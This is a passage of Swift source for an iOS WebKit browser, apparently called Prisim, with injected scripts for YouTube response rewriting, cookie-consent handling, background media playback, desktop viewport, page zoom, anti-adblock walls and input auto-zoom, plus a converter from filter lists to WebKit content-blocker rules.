        for (var key in o) { var v = o[key]; if (v && typeof v === 'object') n += scrub(v, depth + 1); }
        return n;
      }
      function rewrite(text) {
        if (typeof text !== 'string' || text.length < 2) return text;
        var json;
        try { json = JSON.parse(text); } catch (e) { return text; }
        return scrub(json, 0) ? JSON.stringify(json) : text;
      }
      function urlOf(input) {
        try { return typeof input === 'string' ? input : (input && input.url) || String(input); } catch (e) { return ''; }
      }
      var nativeFetch = window.fetch;
      if (typeof nativeFetch === 'function') {
        window.fetch = function (input, init) {
          var p = nativeFetch.apply(this, arguments);
          if (!RE.test(urlOf(input))) return p;
          return p.then(function (res) {
            if (!res || !res.ok) return res;
            return res.clone().text().then(function (text) {
              var body = rewrite(text);
              if (body === text) return res;
              var out = new Response(body, { status: res.status, statusText: res.statusText, headers: res.headers });
              try { Object.defineProperty(out, 'url', { value: res.url }); } catch (e) {}
              return out;
            }, function () { return res; });
          });
        };
      }
      var XP = XMLHttpRequest.prototype, open = XP.open;
      XP.open = function (method, url) {
        // A reused XHR must not hand back the previous response's cached rewrite.
        try { this.__prisimYT = RE.test(String(url)); this.__prisimYTText = undefined; this.__prisimYTObj = 0; } catch (e) {}
        return open.apply(this, arguments);
      };
      function hook(name) {
        var d = Object.getOwnPropertyDescriptor(XP, name);
        if (!d || !d.get || !d.configurable) return;
        Object.defineProperty(XP, name, {
          configurable: true, enumerable: d.enumerable,
          get: function () {
            var v = d.get.call(this);
            if (!this.__prisimYT || this.readyState !== 4) return v;
            if (typeof v === 'string') {
              if (this.__prisimYTText === undefined) this.__prisimYTText = rewrite(v);
              return this.__prisimYTText;
            }
            if (v && typeof v === 'object' && !this.__prisimYTObj) { this.__prisimYTObj = 1; scrub(v, 0); }
            return v;
          }
        });
      }
      hook('responseText');
      hook('response');
    })();
    """
}

// MARK: - Consent-O-Matic

enum ConsentOMatic {
    /// Isolated world for the Consent-O-Matic engine (pages can't see or tamper with it).
    @MainActor static var world: WKContentWorld { WKContentWorld.world(name: "PrisimConsentOMatic") }
}

// MARK: - Autoconsent in frames

/// Frames get the autoconsent bundle only when they come from a known consent-manager host (most cookie dialogs
/// that live in an iframe are served by one of these). A tiny stub, in an isolated world so pages can neither see
/// nor call its message handler, checks the frame's host at document start and asks for the bundle; the native
/// handler then evaluates the bundle in that frame's `.page` world, as the full script did before.
enum AutoconsentFrames {
    static let handlerName = "prisimConsentFrame"

    @MainActor static var world: WKContentWorld { WKContentWorld.world(name: "PrisimConsent") }

    static let stubScript = """
    (function () {
      try { if (window.top === window) return; } catch (e) {}
      var host = String(location.hostname || '').toLowerCase();
      if (!host) return;
      var known = ['onetrust', 'cookielaw.org', 'didomi', 'privacy-mgmt.com', 'sourcepoint', 'trustarc',
                   'consensu.org', 'cookiebot', 'quantcast'];
      for (var i = 0; i < known.length; i++) {
        if (host.indexOf(known[i]) !== -1) {
          try { window.webkit.messageHandlers.\(handlerName).postMessage(1); } catch (e) {}
          return;
        }
      }
    })();
    """

    /// Forwards a frame's request to the manager, held weakly (content controllers retain their handlers).
    final class Handler: NSObject, WKScriptMessageHandler {
        private weak var manager: ContentBlockerManager?

        init(manager: ContentBlockerManager) {
            self.manager = manager
            super.init()
        }

        func userContentController(_ userContentController: WKUserContentController, didReceive message: WKScriptMessage) {
            MainActor.assumeIsolated {
                guard message.world == AutoconsentFrames.world,
                      !message.frameInfo.isMainFrame,
                      let webView = message.webView else { return }
                manager?.injectAutoconsent(into: message.frameInfo, of: webView)
            }
        }
    }
}

// MARK: - Background media playback (ported from Z-Browser's BackgroundPlayback.swift)

/// Videos and streams keep playing with the tab switched, the app closed or the phone locked, as audio
/// (the app's `audio` background mode keeps it running meanwhile).
///
/// Two things stop them otherwise, and the page script answers both, only while something is playing:
/// - Sites pause themselves when the page is hidden: they are told it is still in sight.
/// - WebKit pauses video as the app leaves: that pause is undone.
/// A pause later on, from the lock screen say, stays a pause.
enum BackgroundPlayback {
    static let script = """
    (function () {
      if (window.__zbBackgroundPlay) return;
      Object.defineProperty(window, '__zbBackgroundPlay', { value: true, enumerable: false });

      var playing = new Set();
      var recentPauses = [];
      var keptVisible = false;
      var hiddenAt = 0;
      var GRACE = 1500;

      var proto = Document.prototype;
      var hiddenGetter = Object.getOwnPropertyDescriptor(proto, 'hidden');
      var stateGetter = Object.getOwnPropertyDescriptor(proto, 'visibilityState');
      function reallyHidden() {
        return hiddenGetter ? hiddenGetter.get.call(document) : false;
      }
      if (hiddenGetter && hiddenGetter.get) {
        Object.defineProperty(proto, 'hidden', {
          configurable: true, enumerable: hiddenGetter.enumerable,
          get: function () { return keptVisible ? false : hiddenGetter.get.call(this); }
        });
      }
      if (stateGetter && stateGetter.get) {
        Object.defineProperty(proto, 'visibilityState', {
          configurable: true, enumerable: stateGetter.enumerable,
          get: function () { return keptVisible ? 'visible' : stateGetter.get.call(this); }
        });
      }

      function resume(el) {
        if (!el.paused || el.ended) return;
        try { var p = el.play(); if (p && p.catch) p.catch(function () {}); } catch (e) {}
      }

      window.addEventListener('playing', function (e) {
        if (e.target instanceof HTMLMediaElement) playing.add(e.target);
      }, true);
      window.addEventListener('ended', function (e) { playing.delete(e.target); }, true);
      window.addEventListener('emptied', function (e) { playing.delete(e.target); }, true);
      window.addEventListener('pause', function (e) {
        var el = e.target;
        if (!(el instanceof HTMLMediaElement)) return;
        if (keptVisible && Date.now() - hiddenAt < GRACE) {
          // WebKit's own pause as the app leaves.
          setTimeout(function () { resume(el); }, 0);
          return;
        }
        if (playing.has(el)) recentPauses.push({ el: el, at: Date.now() });
        playing.delete(el);
        recentPauses = recentPauses.filter(function (p) { return Date.now() - p.at < GRACE; });
      }, true);

      window.addEventListener('visibilitychange', function (e) {
        if (reallyHidden()) {
          var now = Date.now();
          var paused = recentPauses.filter(function (p) { return now - p.at < GRACE; });
          if (!playing.size && !paused.length) return;
          keptVisible = true;
          hiddenAt = now;
          e.stopImmediatePropagation();
          paused.forEach(function (p) { playing.add(p.el); resume(p.el); });
          recentPauses = [];
        } else if (keptVisible) {
          // The site never saw the page go: it doesn't see it come back.
          keptVisible = false;
          e.stopImmediatePropagation();
        }
      }, true);
    })();
    """
}

/// Keeps the app running for a while after it leaves the screen (Z-Browser's `BackgroundKeepAlive`), so the
/// open page and its media stay as they were instead of being frozen at once. It plays silence, mixed with
/// other audio, under the `audio` background mode, and stops after `minutes` (iOS then takes over).
@MainActor
final class BackgroundKeepAlive {
    static let shared = BackgroundKeepAlive()
    static let minutes = 20

    /// While running, how often the open pages are asked whether anything still plays.
    private static let recheckSeconds: UInt64 = 15

    private var player: AVAudioPlayer?
    private var stopTask: Task<Void, Never>?
    /// Watches media playback while the app is in the background (see `startIfMediaPlaying(in:)`).
    private var monitorTask: Task<Void, Never>?
    /// Web views of the live tabs, held weakly, whose media decides whether the keep-alive runs.
    private let mediaWebViews = NSHashTable<WKWebView>.weakObjects()
    private var powerObserver: NSObjectProtocol?

    private init() {
        // Low Power Mode: no silent audio at all; stop it at once if the mode turns on in the background.
        powerObserver = NotificationCenter.default.addObserver(
            forName: .NSProcessInfoPowerStateDidChange, object: nil, queue: .main
        ) { _ in
            Task { @MainActor in
                if ProcessInfo.processInfo.isLowPowerModeEnabled { BackgroundKeepAlive.shared.stop() }
            }
        }
    }

    /// True while the silent keep-alive player is running (shown in the Task Manager).
    var isRunning: Bool { player != nil }

    /// The app went to the background: keeps it alive only while one of `webViews` is actually playing media,
    /// and lets iOS suspend it once that media pauses or ends. Skipped entirely in Low Power Mode.
    func startIfMediaPlaying(in webViews: [WKWebView]) {
        // Both `scenePhase == .background` and `didEnterBackgroundNotification` call this for the same transition:
        // the second call must not tear down (and rebuild) a monitor or player that is already running.
        guard monitorTask == nil, player == nil else { return }
        stop()
        guard !ProcessInfo.processInfo.isLowPowerModeEnabled, !webViews.isEmpty else { return }
        webViews.forEach { mediaWebViews.add($0) }
        monitorTask = Task { [weak self] in
            var quietChecks = 0
            var failedStarts = 0
            var waited: UInt64 = 0
            while !Task.isCancelled {
                guard let self else { return }
                let playing = await self.isAnyMediaPlaying()
                if Task.isCancelled { return }
                if playing {
                    quietChecks = 0
                    self.start()
                    if !self.isRunning {
                        // The silent player couldn't start (audio session refused): give up rather than polling
                        // every 2 s for as long as the page plays.
                        failedStarts += 1
                        if failedStarts >= 3 {
                            self.stop()
                            return
                        }
                    }
                } else if self.isRunning {
                    // Two quiet checks in a row (paused, ended): stop and let iOS suspend the app.
                    quietChecks += 1
                    if quietChecks >= 2 {
                        self.stop()
                        return
                    }
                } else if waited >= 4 {
                    // Nothing was playing as the app left (WebKit's own pause is undone within ~1.5 s).
                    self.mediaWebViews.removeAllObjects()
                    self.monitorTask = nil
                    return
                }
                let step: UInt64 = self.isRunning ? Self.recheckSeconds : 2
                try? await Task.sleep(nanoseconds: step * 1_000_000_000)
                waited += step
            }
        }
    }

    /// True when any watched web view reports playing media. A web content process that doesn't answer
    /// within 3 s (suspended: nothing plays there) counts as not playing.
    private func isAnyMediaPlaying() async -> Bool {
        for webView in mediaWebViews.allObjects {
            let state: WKMediaPlaybackState = await withCheckedContinuation { continuation in
                let once = MediaStateReply(continuation)
                webView.requestMediaPlaybackState { once.resume($0) }
                DispatchQueue.main.asyncAfter(deadline: .now() + 3) { once.resume(.none) }
            }
            if state == .playing { return true }
        }
        return false
    }

    func start() {
        guard player == nil, !ProcessInfo.processInfo.isLowPowerModeEnabled else { return }
        let session = AVAudioSession.sharedInstance()
        // Mixed: music from another app keeps playing, and the browser doesn't take over the lock screen.
        // A page already playing has set its own category.
        if session.category != .playback {
            try? session.setCategory(.playback, mode: .default, options: [.mixWithOthers])
        }
        try? session.setActive(true)
        guard let player = try? AVAudioPlayer(data: Self.silence) else { return }
        player.numberOfLoops = -1
        player.volume = 0.01
        guard player.play() else { return }
        self.player = player
        let minutes = Self.minutes
        stopTask = Task { [weak self] in
            try? await Task.sleep(nanoseconds: UInt64(minutes) * 60 * 1_000_000_000)
            guard !Task.isCancelled else { return }
            self?.stop()
        }
    }

    /// Back in the app, the media stopped, Low Power Mode, or the time is up. The audio session stays as it
    /// is: a video playing in the background must not stop with it.
    func stop() {
        monitorTask?.cancel()
        monitorTask = nil
        mediaWebViews.removeAllObjects()
        stopTask?.cancel()
        stopTask = nil
        player?.stop()
        player = nil
    }

    /// One second of silence, 8 kHz 16-bit mono WAV.
    private static let silence: Data = {
        let rate: UInt32 = 8_000
        let samples = Data(count: Int(rate) * 2)
        var data = Data()
        func append<T>(_ value: T) { withUnsafeBytes(of: value) { data.append(contentsOf: $0) } }
        data.append(contentsOf: Array("RIFF".utf8))
        append(UInt32(36 + samples.count).littleEndian)
        data.append(contentsOf: Array("WAVEfmt ".utf8))
        append(UInt32(16).littleEndian)
        append(UInt16(1).littleEndian)
        append(UInt16(1).littleEndian)
        append(rate.littleEndian)
        append((rate * 2).littleEndian)
        append(UInt16(2).littleEndian)
        append(UInt16(16).littleEndian)
        data.append(contentsOf: Array("data".utf8))
        append(UInt32(samples.count).littleEndian)
        data.append(samples)
        return data
    }()
}

/// Resumes a media-state query exactly once: with WebKit's answer, or with `.none` when the timeout fires first.
private final class MediaStateReply: @unchecked Sendable {
    private let lock = NSLock()
    private var continuation: CheckedContinuation<WKMediaPlaybackState, Never>?

    init(_ continuation: CheckedContinuation<WKMediaPlaybackState, Never>) {
        self.continuation = continuation
    }

    func resume(_ state: WKMediaPlaybackState) {
        lock.lock()
        let pending = continuation
        continuation = nil
        lock.unlock()
        pending?.resume(returning: state)
    }
}

// MARK: - Desktop viewport (ported from Z-Browser's DesktopViewportScript.swift)

/// "Request Desktop Website" for pages that size themselves to the screen. The desktop user agent alone leaves
/// `<meta name="viewport" content="width=device-width">` in charge, so a responsive site still lays out at phone
/// width. Like Safari, this rewrites the page's viewport tags to a desktop width, also when a script adds or
/// changes one later. Prisim installs it on every iPhone tab; it only acts when the tab sends the desktop
/// (Macintosh) user agent, i.e. while "Request Desktop Website" is on.
enum DesktopViewportScript {
    /// Safari's layout width for a desktop page on a phone.
    static let width = 980

    static let source = """
    (function () {
      // Only the top document: a frame is laid out inside its parent's width.
      try {
        if (window.self !== window.top) return;
      } catch (e) {
        return;
      }
      if (!/Macintosh/.test(navigator.userAgent)) return;
      var wanted = 'width=\(width)';
      function fix() {
        var tags = document.querySelectorAll('meta[name="viewport" i]');
        for (var i = 0; i < tags.length; i++) {
          if (tags[i].getAttribute('content') !== wanted) tags[i].setAttribute('content', wanted);
        }
      }
      fix();
      new MutationObserver(function (records) {
        for (var i = 0; i < records.length; i++) {
          var record = records[i];
          if (record.type === 'attributes') {
            if (record.target.nodeName === 'META') return fix();
            continue;
          }
          for (var j = 0; j < record.addedNodes.length; j++) {
            var node = record.addedNodes[j];
            // A whole head or fragment comes in as one node, its tags inside.
            if (node.nodeName === 'META' || (node.querySelector && node.querySelector('meta'))) return fix();
          }
        }
      }).observe(document, { childList: true, subtree: true, attributes: true, attributeFilter: ['content', 'name'] });
    })()
    """
}

// MARK: - Page zoom (ported from Z-Browser's PageZoomScript)

/// CSS page zoom on the root element. `WKWebView.pageZoom` scales without reflowing, so a zoomed-in page would
/// run off the right edge; CSS `zoom` reflows the text to the screen width.
enum PageZoomScript {
    static let levels: [Double] = [0.5, 0.75, 0.85, 1.0, 1.15, 1.25, 1.5, 1.75, 2.0]

    static func percentLabel(_ zoom: Double) -> String {
        "\(Int((zoom * 100).rounded()))%"
    }

    /// Applies `zoom` (1.0 = 100%) to the loaded document. Idempotent, so it is safe to run after every navigation.
    static func source(for zoom: Double) -> String {
        let body = abs(zoom - 1.0) <= 0.001
            ? "root.style.removeProperty('zoom');"
            : "root.style.zoom = '\(String(format: "%.2f", zoom))';"
        return """
        (function () {
          // Only the top document: an embedded frame is already scaled with its parent's layout.
          try {
            if (window.self !== window.top) return;
          } catch (e) {
            return;
          }
          function apply() {
            var root = document.documentElement;
            if (!root) return;
            \(body)
          }
          if (document.documentElement) apply();
          else document.addEventListener('DOMContentLoaded', apply, false);
        })()
        """
    }
}

// MARK: - Anti-Anti-Adblock (per site, experimental)

/// Neutralises common "turn off your ad blocker" walls on the sites where the user switched it on (Page Tools).
/// Runs at document start in the `.page` world, before the site's own scripts, and only touches:
/// - the FuckAdBlock / BlockAdBlock / SniffAdBlock libraries (replaced by stubs that always report "no ad blocker"),
/// - `canRunAds`-style flags that bait `ads.js` files set,
/// - bait elements (empty `adsbox` / `ad-banner`-like boxes) that detectors measure after the blocker hid them,
/// - load errors of bait ad scripts / fetches, which are reported as successful loads.
/// Real content is never changed: everything else falls through to the original APIs.
enum AntiAdblockWall {
    static let script = #"""
    (function () {
      'use strict';
      if (window.__prisimAAB) return;
      try { Object.defineProperty(window, '__prisimAAB', { value: true }); } catch (e) { return; }

      // 1. Detector libraries: stubs that never fire "detected".
      function Detector(options) { this._options = options || {}; this._events = { detected: [], notDetected: [] }; }
      Detector.prototype._fireNotDetected = function () {
        var list = this._events.notDetected.slice();
        setTimeout(function () { list.forEach(function (fn) { try { fn(); } catch (e) {} }); }, 1);
      };
      Detector.prototype.setOption = function (a, b) {
        if (typeof a === 'object' && a) { for (var k in a) this._options[k] = a[k]; } else { this._options[a] = b; }
        return this;
      };
      Detector.prototype.check = function () { this._fireNotDetected(); return true; };
      Detector.prototype.emitEvent = function (detected) { if (!detected) this._fireNotDetected(); return this; };
      Detector.prototype.clearEvent = function () { this._events = { detected: [], notDetected: [] }; };
      Detector.prototype.on = function (detected, fn) {
        if (typeof fn !== 'function') return this;
        if (!detected) { this._events.notDetected.push(fn); this._fireNotDetected(); }
        return this;
      };
      Detector.prototype.onDetected = function () { return this; };
      Detector.prototype.onNotDetected = function (fn) { return this.on(false, fn); };

      function lock(name, value) {
        try {
          Object.defineProperty(window, name, {
            // Configurable, so a page's own `function canRunAds() {}` still declares fine.
            configurable: true, enumerable: false,
            get: function () { return value; },
            set: function () {}
          });
        } catch (e) {}
      }
      [['FuckAdBlock', 'fuckAdBlock'], ['BlockAdBlock', 'blockAdBlock'], ['SniffAdBlock', 'sniffAdBlock']]
        .forEach(function (pair) {
          var Ctor = function (options) { Detector.call(this, options); };
          Ctor.prototype = Object.create(Detector.prototype);
          Ctor.prototype.constructor = Ctor;
          lock(pair[0], Ctor);
          lock(pair[1], new Ctor());
        });

      // 2. Flags bait scripts (ads.js, advertisement.js, ...) set when they are allowed to load.
      ['canRunAds', 'canShowAds', 'adsLoaded'].forEach(function (name) { lock(name, true); });
      ['isAdBlockActive', 'adBlockDetected', 'adblockDetected', 'adBlockEnabled', 'adblockEnabled', 'isAdBlocked']
        .forEach(function (name) { lock(name, false); });

      // 3. Bait elements: an empty box with an ad-like class or id that the blocker's cosmetic filters hid.
      var BAIT = /(^|[\s_-])(ads?box|adsbygoogle|ad[-_]?(banner|box|block|container|placement|slot|unit|zone|wrapper|space)|ads?[-_]?(text|placeholder)|banner[-_]?ads?|pub_\d+x\d+|text[-_]?ads?|sponsor(ed)?[-_]?ads?|advert(isement|s)?|doubleclick|afs_ads|adbanner|adsense)([\s_-]|$)/i;
      function isBait(el) {
        try {
          if (!el || el.nodeType !== 1 || el === document.documentElement || el === document.body) return false;
          var label = (typeof el.className === 'string' ? el.className : '') + ' ' + (el.id || '');
          if (!BAIT.test(label) || el.children.length > 2) return false;
          return (el.textContent || '').replace(/[\s ]/g, '').length === 0;
        } catch (e) { return false; }
      }
      function patchGetter(proto, prop, fake) {
        try {
          var desc = Object.getOwnPropertyDescriptor(proto, prop);
          if (!desc || !desc.get) return;
          var original = desc.get;
          Object.defineProperty(proto, prop, {
            configurable: true, enumerable: desc.enumerable,
            get: function () {
              var value = original.call(this);
              return (!value && isBait(this)) ? fake(this) : value;
            }
          });
        } catch (e) {}
      }
      var one = function () { return 1; };
      patchGetter(HTMLElement.prototype, 'offsetHeight', one);
      patchGetter(HTMLElement.prototype, 'offsetWidth', one);
      patchGetter(HTMLElement.prototype, 'offsetParent', function (el) { return el.parentElement || document.body; });
      patchGetter(Element.prototype, 'clientHeight', one);
      patchGetter(Element.prototype, 'clientWidth', one);
      try {
        var originalGCS = window.getComputedStyle;
        window.getComputedStyle = function (el) {
          var style = originalGCS.apply(this, arguments);
          if (!isBait(el)) return style;
          return new Proxy(style, {
            get: function (target, prop) {
              if (prop === 'display') return target.display === 'none' ? 'block' : target.display;
              if (prop === 'visibility') return 'visible';
              if (prop === 'getPropertyValue') {
                return function (name) {
                  if (name === 'display') return target.display === 'none' ? 'block' : target.display;
                  if (name === 'visibility') return 'visible';
                  return target.getPropertyValue(name);
                };
              }
              var value = target[prop];
              return typeof value === 'function' ? value.bind(target) : value;
            }
          });
        };
      } catch (e) {}

      // 4. Bait ad scripts / requests that the blocker stopped: report them as loaded.
      var BAIT_URL = /(\/|\.|^)(ads?|adsbygoogle|advert(isement|s)?|adframe|ad[-_]?(banner|block|test|check)|prebid|show_ads(_impl)?|pagead2?)(\.min)?\.js(\?|$)|pagead2\.googlesyndication\.com|googleads\.g\.doubleclick\.net|static\.doubleclick\.net|adservice\.google\./i;
      window.addEventListener('error', function (event) {
        var el = event.target;
        if (!el || el.tagName !== 'SCRIPT' || !BAIT_URL.test(el.src || '')) return;
        event.stopImmediatePropagation();
        try { el.dispatchEvent(new Event('load')); } catch (e) {}
      }, true);
      try {
        if (window.adsbygoogle === undefined) {
          var queue = [];
          queue.loaded = true;
          window.adsbygoogle = queue;
        }
      } catch (e) {}
      try {
        var originalFetch = window.fetch;
        if (typeof originalFetch === 'function') {
          window.fetch = function (input) {
            var url = '';
            try { url = typeof input === 'string' ? input : (input && input.url) || String(input); } catch (e) {}
            var request = originalFetch.apply(this, arguments);
            if (!BAIT_URL.test(url)) return request;
            return request.catch(function () { return new Response('', { status: 200 }); });
          };
        }
      } catch (e) {}
    })();
    """#
}

// MARK: - Disable input auto-zoom

/// Settings > Customization > Disable Input Auto-Zoom (`ag_disableInputAutoZoom`, on by default).
/// WebKit zooms in when a field with text under 16 px is focused, unless the page's viewport caps the scale at 1.
/// The page script adds `maximum-scale=1` to the page's viewport tag; because every tab's configuration sets
/// `ignoresViewportScaleLimits` (as Safari does), pinch-to-zoom keeps working while focus zoom stops.
/// Pages without a viewport tag (desktop layouts) and Request Desktop Website mode are left alone.
enum InputAutoZoom {
    static let storageKey = "ag_disableInputAutoZoom"
    static let defaultEnabled = true

    static var isEnabled: Bool {
        UserDefaults.standard.object(forKey: storageKey) as? Bool ?? defaultEnabled
    }

    static let script = #"""
    (function () {
      try { if (window.self !== window.top) return; } catch (e) { return; }
      if (/Macintosh/.test(navigator.userAgent)) return;
      function fix(tag) {
        var content = tag.getAttribute('content') || '';
        if (/maximum-scale\s*=\s*1(\.0*)?\s*($|[,;])/i.test(content)) return;
        var parts = content.split(/[,;]/).map(function (p) { return p.trim(); })
          .filter(function (p) { return p && !/^maximum-scale\s*=/i.test(p); });
        parts.push('maximum-scale=1');
        tag.setAttribute('content', parts.join(', '));
      }
      function scan() {
        var tags = document.querySelectorAll('meta[name="viewport" i]');
        for (var i = 0; i < tags.length; i++) fix(tags[i]);
      }
      // Only <head> is watched, once it exists: watching the whole document ran this for every node a page ever added.
      // A viewport tag the parser put in <body>, or a replaced <head>, is caught when the document has been parsed
      // and again when it has loaded.
      var watched = null;
      var observer = new MutationObserver(function (records) {
        if (document.head !== watched) return watch();
        for (var i = 0; i < records.length; i++) {
          var r = records[i];
          if (r.type === 'attributes') { if (r.target.nodeName === 'META') return scan(); continue; }
          for (var j = 0; j < r.addedNodes.length; j++) {
            var node = r.addedNodes[j];
            if (node.nodeName === 'META' || (node.querySelector && node.querySelector('meta'))) return scan();
          }
        }
      });
      function watch() {
        var head = document.head;
        if (!head) {
          observer.observe(document, { childList: true, subtree: true });
        } else if (head !== watched) {
          observer.disconnect();
          watched = head;
          observer.observe(head, { childList: true, subtree: true, attributes: true, attributeFilter: ['content', 'name'] });
        }
        scan();
      }
      watch();
      document.addEventListener('DOMContentLoaded', watch);
      window.addEventListener('load', watch);
    })();
    """#
}

// MARK: - Custom blocklist converter
// BEGIN CustomBlocklistConverter (pure Foundation: scripts can compile this block on macOS to test it)

/// Converts user-supplied filter lists (AdBlock Plus / uBlock Origin syntax, hosts files, bare domains, or raw WebKit
/// content-blocker JSON) into WebKit content rules. Mirrors the conventions of `scripts/build_filter_lists.py`:
/// url-filter regexes use only WebKit's supported subset (no `|`, `{}`, `\d`, non-ASCII), `if-domain` and
/// `unless-domain` are never combined, and anything that can't be expressed safely is skipped rather than
/// risking a compile error for the whole list.
enum CustomBlocklistConverter {
    /// WebKit rejects a list with more than 150,000 rules; stay safely below that.
    static let maxRules = 145_000

    struct Output {
        var blocking: [[String: Any]] = []
        var cosmetic: [[String: Any]] = []
        var raw: [[String: Any]] = []
        var exceptions: [[String: Any]] = []
        var skipped = 0
        var count: Int { blocking.count + cosmetic.count + raw.count + exceptions.count }
    }

    struct Encoded: Sendable {
        let json: String
        let ruleCount: Int
        let truncated: Int
    }

    static let hostPrefix = "^[^:]+://+([^:/]+\\.)?"
    private static let regexSpecial: Set<Character> = [".", "+", "?", "(", ")", "[", "]", "{", "}", "\\", "$", "^", "|"]
    private static let localHosts: Set<String> = [
        "localhost", "localhost.localdomain", "local", "broadcasthost", "ip6-localhost", "ip6-loopback",
        "ip6-localnet", "ip6-mcastprefix", "ip6-allnodes", "ip6-allrouters", "ip6-allhosts", "0.0.0.0",
    ]
    private static let resourceTypes: [String: [String]] = [
        "script": ["script"], "image": ["image"], "stylesheet": ["style-sheet"], "css": ["style-sheet"],
        "font": ["font"], "media": ["media"], "object": ["media"], "xmlhttprequest": ["raw"], "xhr": ["raw"],
        "subdocument": ["document"], "frame": ["document"], "document": ["document"], "doc": ["document"],
        "ping": ["raw"], "beacon": ["raw"], "websocket": ["raw"], "other": ["raw"], "popup": ["popup"],
        "svg": ["svg-document"],
    ]
    private static let allTypes = ["image", "style-sheet", "script", "font", "raw", "svg-document", "media", "popup", "document"]
    private static let ignoredOptions: Set<String> = [
        "important", "all", "match-case", "~match-case", "1p", "3p", "first-party", "third-party", "~third-party",
        "~first-party", "~1p", "~3p", "strict1p", "strict3p", "_",
    ]
    private static let unsupportedSelectorTokens = [
        ":-abp-", ":has-text", ":contains", ":matches-", ":upward", ":xpath", ":remove", ":style", ":min-text-length",
        ":watch-attr", ":others", ":if(", ":if-not", ":nth-ancestor", ":properties", ":shadow", ":spath",
    ]

    /// Converts one list's text. Lines that can't be expressed in WebKit's rule format are counted in `skipped`.
    static func convert(_ text: String) -> Output {
        var output = Output()
        let trimmed = text.trimmingCharacters(in: .whitespacesAndNewlines)
        if trimmed.hasPrefix("["), let raw = rawWebKitRules(trimmed) {
            // Pasted JSON can carry selectors too: the same exfiltration check applies to its css-display-none rules.
            output.raw = raw.filter { rule in
                guard let selector = (rule["action"] as? [String: Any])?["selector"] as? String else { return true }
                return !containsCSSExfiltrationVector(selector)
            }
            output.skipped = raw.count - output.raw.count
            return output
        }

        var blockedDomains = Set<String>()
        var seenFilters = Set<String>()
        // Selectors grouped by their domain scope, so many cosmetic rules share one WebKit rule.
        var cosmeticGroups: [String: [String]] = [:]
        var cosmeticOrder: [String] = []
        var seenSelectors = Set<String>()

        func blockDomain(_ domain: String) {
            guard blockedDomains.insert(domain).inserted else { return }
            output.blocking.append(["trigger": ["url-filter": hostRegex(domain)], "action": ["type": "block"]])
        }

        text.enumerateLines { rawLine, _ in
            var line = rawLine
            if let first = line.utf8.first, let last = line.utf8.last,
               first == 0x20 || first == 0x09 || last == 0x20 || last == 0x09 || last == 0x0D {
                line = line.trimmingCharacters(in: .whitespacesAndNewlines)
            }
            guard !line.isEmpty, !line.hasPrefix("!"), !line.hasPrefix("[") else { return }
            if line.hasPrefix("#") && !line.hasPrefix("##") { return } // hosts-file comment

            // Cosmetic filters: `##selector`, `example.com##selector`.
            if let cosmetic = cosmeticParts(line) {
                guard let cosmetic, selectorIsSupported(cosmetic.selector) else { output.skipped += 1; return }
                guard let scope = domainScope(cosmetic.domains, separator: ",") else { output.skipped += 1; return }
                guard seenSelectors.insert(scope.key + "\u{1}" + cosmetic.selector).inserted else { return }
                if cosmeticGroups[scope.key] == nil { cosmeticOrder.append(scope.key) }
                cosmeticGroups[scope.key, default: []].append(cosmetic.selector)
                return
            }

            // Hosts files: `0.0.0.0 domain [domain…] [# comment]`.
            let tokens = line.split(whereSeparator: { $0 == " " || $0 == "\t" }).map(String.init)
            if tokens.count >= 2, isHostsAddress(tokens[0]) {
                var usable = false
                for token in tokens.dropFirst() {
                    if token.hasPrefix("#") { break }
                    let domain = token.lowercased()
                    if localHosts.contains(domain) || domain.hasPrefix("ip6-") { usable = true; continue } // loopback entries
                    if isDomain(domain) { blockDomain(domain); usable = true }
                }
                if !usable { output.skipped += 1 }
                return
            }

            // Bare domains (one per line), optionally `*.domain` / `.domain`.
            var bare = line.lowercased()
            if bare.hasPrefix("*.") { bare.removeFirst(2) } else if bare.hasPrefix(".") { bare.removeFirst() }
            if isDomain(bare) {
                if !localHosts.contains(bare) { blockDomain(bare) }
                return
            }

            // Network filters.
            let isException = line.hasPrefix("@@")
            if isException { line.removeFirst(2) }
            guard let rule = networkRule(line, isException: isException) else { output.skipped += 1; return }
            if !isException, rule.isPlainHost, let host = rule.host {
                blockDomain(host)
                return
            }
            let key = (isException ? "@@" : "") + rule.dedupeKey
            guard seenFilters.insert(key).inserted else { return }
            if isException { output.exceptions.append(rule.json) } else { output.blocking.append(rule.json) }
        }

        for key in cosmeticOrder {
            guard let selectors = cosmeticGroups[key] else { continue }
            let scope = domainScopeFromKey(key)
            for start in stride(from: 0, to: selectors.count, by: 25) {
                var trigger: [String: Any] = ["url-filter": ".*"]
                if let field = scope.field { trigger[field] = scope.domains }
                let chunk = selectors[start..<min(start + 25, selectors.count)].joined(separator: ", ")
                output.cosmetic.append(["trigger": trigger, "action": ["type": "css-display-none", "selector": chunk]])
            }
        }
        return output
    }

    /// Merges converted lists into one WebKit JSON array: blocking and cosmetic rules first, raw JSON next, and
    /// `ignore-previous-rules` exceptions last (they only override rules that come before them). Capped at `cap`.
    static func encode(_ outputs: [Output], cap: Int = maxRules, includeCosmeticAndRaw: Bool = true) -> Encoded? {
        let exceptions = outputs.flatMap(\.exceptions)
        var main = outputs.flatMap(\.blocking)
        if includeCosmeticAndRaw {
            main += outputs.flatMap(\.cosmetic)
            main += outputs.flatMap(\.raw)
        }
        let total = main.count + exceptions.count
        let keptExceptions = Array(exceptions.prefix(cap / 4))
        let keptMain = Array(main.prefix(cap - keptExceptions.count))
        let rules = keptMain + keptExceptions
        guard !rules.isEmpty,
              let data = try? JSONSerialization.data(withJSONObject: rules),
              let json = String(data: data, encoding: .utf8) else { return nil }
        return Encoded(json: json, ruleCount: rules.count, truncated: total - rules.count)
    }

    // MARK: Helpers

    /// A pasted / imported WebKit content-blocker JSON array, or nil when the text isn't one.
    static func rawWebKitRules(_ text: String) -> [[String: Any]]? {
        guard let data = text.data(using: .utf8),
              let array = try? JSONSerialization.jsonObject(with: data) as? [[String: Any]] else { return nil }
        let valid = array.filter { $0["trigger"] is [String: Any] && $0["action"] is [String: Any] }
        return valid.count == array.count ? valid : nil
    }

    static func hostRegex(_ host: String) -> String {
        var regex = hostPrefix
        regex.reserveCapacity(hostPrefix.utf8.count + host.utf8.count + 12)
        for c in host {
            if c == "." { regex += "\\." } else { regex.append(c) }
        }
        return regex + "[/:]"
    }

    /// ASCII host name check on UTF-8 bytes (hot path: hosts files have 100k+ lines).
    static func isDomain(_ string: String) -> Bool {
        let bytes = string.utf8
        guard bytes.count >= 3, bytes.count <= 253, let first = bytes.first, let last = bytes.last,
              first != UInt8(ascii: "."), first != UInt8(ascii: "-"),
